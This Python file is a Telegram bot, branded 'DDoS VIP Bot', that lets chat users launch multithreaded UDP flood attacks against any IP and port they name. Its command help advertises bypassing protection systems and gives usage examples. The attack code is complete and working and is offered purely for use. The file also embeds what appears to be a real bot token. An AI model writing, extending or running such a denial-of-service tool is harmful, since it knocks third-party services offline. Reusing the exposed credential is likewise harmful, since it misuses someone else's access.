import asyncio
import socket
import random
import time
import threading
from telegram import Update
from telegram.ext import Application, CommandHandler, ContextTypes
import logging

# Configure logging
logging.basicConfig(level=logging.INFO)
logger = logging.getLogger(__name__)

class DDoSVIPBot:
    def __init__(self, token):
        self.token = token
        self.attacks = {}
        self.running_attacks = {}
        
    async def start(self, update: Update, context: ContextTypes.DEFAULT_TYPE):
        """Handle /start command"""
        user = update.effective_user
        welcome_text = f"""
🔥 DDoS VIP Bot - UDP StdHex Premium

Welcome {user.first_name}!

⚡ Exclusive UDP StdHex Method
🎯 High Performance Attack
🚀 10 Threads Default

Available Commands:
/run <ip> <port> <time> <size> - Launch UDP StdHex attack
/methods - Show attack method details
/status - Check attack status
/stop - Stop all attacks

Example:
/run 1.1.1.1 80 60 1024
        """
        await update.message.reply_text(welcome_text)

    async def methods(self, update: Update, context: ContextTypes.DEFAULT_TYPE):
        """Handle /methods command"""
        methods_text = """
🔥 UDP STDHEX - VIP ATTACK METHOD

⚡ HIGH PERFORMANCE UDP FLOOD
🎯 Exclusive StdHex Payload
🚀 10 Threads Default
💥 Maximum Bandwidth Utilization
🛡️ Bypass Protection Systems

Payload: DEADBEEF + Random Data
Protocol: UDP
Threads: 10 (Default)
Max Time: 3600 seconds
Max Size: 65500 bytes

Usage: /run IP PORT TIME SIZE
Example: /run 192.168.1.1 80 60 1024
        """
        await update.message.reply_text(methods_text)

    def udp_stdhex_attack(self, ip, port, duration, packet_size, attack_id, user_id):
        """VIP UDP StdHex Attack - High Performance"""
        start_time = time.time()
        end_time = start_time + duration
        packet_count = 0
        thread_count = 10  # Default 10 threads
        
        # Store attack info
        self.running_attacks[attack_id] = {
            'user_id': user_id,
            'method': 'UDP STDHEX',
            'target': f"{ip}:{port}",
            'start_time': start_time,
            'packets_sent': 0,
            'status': 'running'
        }
        
        def udp_stdhex_thread(thread_id):
            local_count = 0
            sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
            sock.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
            
            while time.time() < end_time and self.running_attacks[attack_id]['status'] == 'running':
                try:
                    # VIP StdHex payload - DEADBEEF + random data
                    hex_prefix = bytes.fromhex("DEADBEEF")
                    random_data = random.randbytes(packet_size - 4)
                    payload = hex_prefix + random_data
                    
                    # High-speed packet sending
                    for _ in range(15):  # Burst sending for high performance
                        sock.sendto(payload, (ip, port))
                        local_count += 1
                        
                    # Update global count periodically
                    if local_count % 100 == 0:
                        self.running_attacks[attack_id]['packets_sent'] += local_count
                        local_count = 0
                        
                except Exception as e:
                    continue
            
            sock.close()
            self.running_attacks[attack_id]['packets_sent'] += local_count
        
        # Start VIP attack threads
        threads = []
        for i in range(thread_count):
            thread = threading.Thread(target=udp_stdhex_thread, args=(i,))
            thread.daemon = True
            thread.start()
            threads.append(thread)
        
        # Wait for attack completion
        for thread in threads:
            thread.join()
        
        self.running_attacks[attack_id]['status'] = 'completed'
        return self.running_attacks[attack_id]['packets_sent']

    async def run_attack(self, update: Update, context: ContextTypes.DEFAULT_TYPE):
        """Handle /run command"""
        user = update.effective_user
        user_id = user.id
        
        # Check parameters
        if len(context.args) != 4:
            await update.message.reply_text(
                "Invalid syntax!\n"
                "Usage: /run <ip> <port> <time> <size>\n"
                "Example: /run 1.1.1.1 80 60 1024"
            )
            return
        
        ip, port_str, time_str, size_str = context.args
        
        # Validate parameters
        try:
            port = int(port_str)
            duration = int(time_str)
            packet_size = int(size_str)
                
            if duration > 3600:  # Max 1 hour
                await update.message.reply_text("Time limit exceeded! Max 3600 seconds")
                return
                
            if packet_size > 65500:  # Max UDP packet size
                await update.message.reply_text("Packet size too large! Max 65500 bytes")
                return
                
            if packet_size < 10:  # Min packet size for StdHex
                await update.message.reply_text("Packet size too small! Min 10 bytes")
                return
                
        except ValueError:
            await update.message.reply_text("Invalid parameters! Port, time, and size must be numbers")
            return
        
        # Generate attack ID
        attack_id = f"{user_id}_{int(time.time())}"
        
        # Send attack initiation message
        init_message = await update.message.reply_text(
            f"🔥 Launching VIP UDP StdHex Attack\n\n"
            f"Method: UDP STDHEX\n"
            f"Target: {ip}:{port}\n"
            f"Duration: {duration} seconds\n"
            f"Packet Size: {packet_size} bytes\n"
            f"Threads: 10 (Default)\n"
            f"Payload: DEADBEEF + Random Data\n"
            f"Status: Initializing...\n\n"
            f"Attack ID: {attack_id}"
        )
        
        # Start attack in background
        asyncio.create_task(
            self.execute_attack(update, context, ip, port, duration, packet_size, attack_id, init_message.message_id)
        )

    async def execute_attack(self, update: Update, context: ContextTypes.DEFAULT_TYPE, ip, port, duration, packet_size, attack_id, message_id):
        """Execute the attack and update progress"""
        user = update.effective_user
        
        try:
            # Update status to running
            await context.bot.edit_message_text(
                chat_id=update.effective_chat.id,
                message_id=message_id,
                text=
                f"⚡ VIP UDP StdHex Attack Running\n\n"
                f"Method: UDP STDHEX\n"
                f"Target: {ip}:{port}\n"
                f"Duration: {duration} seconds\n"
                f"Packet Size: {packet_size} bytes\n"
                f"Threads: 10\n"
                f"Payload: DEADBEEF + Random Data\n"
                f"Status: ATTACKING\n\n"
                f"Attack ID: {attack_id}"
            )
            
            # Execute UDP StdHex attack
            total_packets = self.udp_stdhex_attack(ip, port, duration, packet_size, attack_id, user.id)
            
            # Calculate statistics
            total_bytes = total_packets * packet_size
            bandwidth_mbps = (total_bytes * 8) / (duration * 1000000)
            packets_per_second = total_packets / duration
            
            # Send completion message
            await context.bot.edit_message_text(
                chat_id=update.effective_chat.id,
                message_id=message_id,
                text=
                f"✅ VIP Attack Completed\n\n"
                f"Method: UDP STDHEX\n"
                f"Target: {ip}:{port}\n"
                f"Duration: {duration} seconds\n"
                f"Packets Sent: {total_packets:,}\n"
                f"Data Sent: {total_bytes / (1024*1024):.2f} MB\n"
                f"Bandwidth: {bandwidth_mbps:.2f} Mbps\n"
                f"Speed: {packets_per_second:.0f} pps\n"
                f"Status: COMPLETED\n\n"
                f"🔥 Attack finished successfully!"
            )
            
            # Clean up
            if attack_id in self.running_attacks:
                del self.running_attacks[attack_id]
                
        except Exception as e:
            logger.error(f"Attack error: {e}")
            await context.bot.edit_message_text(
                chat_id=update.effective_chat.id,
                message_id=message_id,
                text=f"❌ Attack Failed\n\nError: {str(e)}"
            )

    async def status(self, update: Update, context: ContextTypes.DEFAULT_TYPE):
        """Handle /status command"""
        user_id = update.effective_user.id
        
        # Find user's running attacks
        user_attacks = []
        for attack_id, attack_info in self.running_attacks.items():
            if attack_info['user_id'] == user_id and attack_info['status'] == 'running':
                user_attacks.append(attack_info)
        
        if not user_attacks:
            await update.message.reply_text("📊 No active attacks\n\nNo attacks currently running.")
            return
        
        status_text = "📊 VIP Attack Status\n\n"
        for attack in user_attacks:
            elapsed = time.time() - attack['start_time']
            bandwidth = (attack['packets_sent'] * packet_size * 8) / (elapsed * 1000000) if elapsed > 0 else 0
            packets_per_second = attack['packets_sent'] / elapsed if elapsed > 0 else 0
            
            status_text += (
                f"Method: {attack['method']}\n"
                f"Target: {attack['target']}\n"
                f"Packets: {attack['packets_sent']:,}\n"
                f"Bandwidth: {bandwidth:.2f} Mbps\n"
                f"Speed: {packets_per_second:.0f} pps\n"
                f"Elapsed: {elapsed:.1f}s\n"
                f"Status: RUNNING\n\n"
            )
        
        await update.message.reply_text(status_text)

    async def stop(self, update: Update, context: ContextTypes.DEFAULT_TYPE):
        """Handle /stop command"""
        user_id = update.effective_user.id
        
        stopped_count = 0
        for attack_id, attack_info in self.running_attacks.items():
            if attack_info['user_id'] == user_id and attack_info['status'] == 'running':
                attack_info['status'] = 'stopped'
                stopped_count += 1
        
        if stopped_count > 0:
            await update.message.reply_text(f"🛑 Stopped {stopped_count} VIP attacks")
        else:
            await update.message.reply_text("ℹ️ No running attacks to stop")

    def run(self):
        """Start the bot"""
        application = Application.builder().token(self.token).build()
        
        # Add command handlers
        application.add_handler(CommandHandler("start", self.start))
        application.add_handler(CommandHandler("methods", self.methods))
        application.add_handler(CommandHandler("run", self.run_attack))
        application.add_handler(CommandHandler("status", self.status))
        application.add_handler(CommandHandler("stop", self.stop))
        
        # Start the bot
        print("🤖 DDoS VIP Bot (UDP StdHex) is running...")
        application.run_polling()

# Usage
if __name__ == "__main__":
    # Replace with your bot token
    BOT_TOKEN = "8458872310:AAFLv38vIePwGrl8ccSGK-eDX2FS2Jcmj4E"
    
    bot = DDoSVIPBot(BOT_TOKEN)
    bot.run()
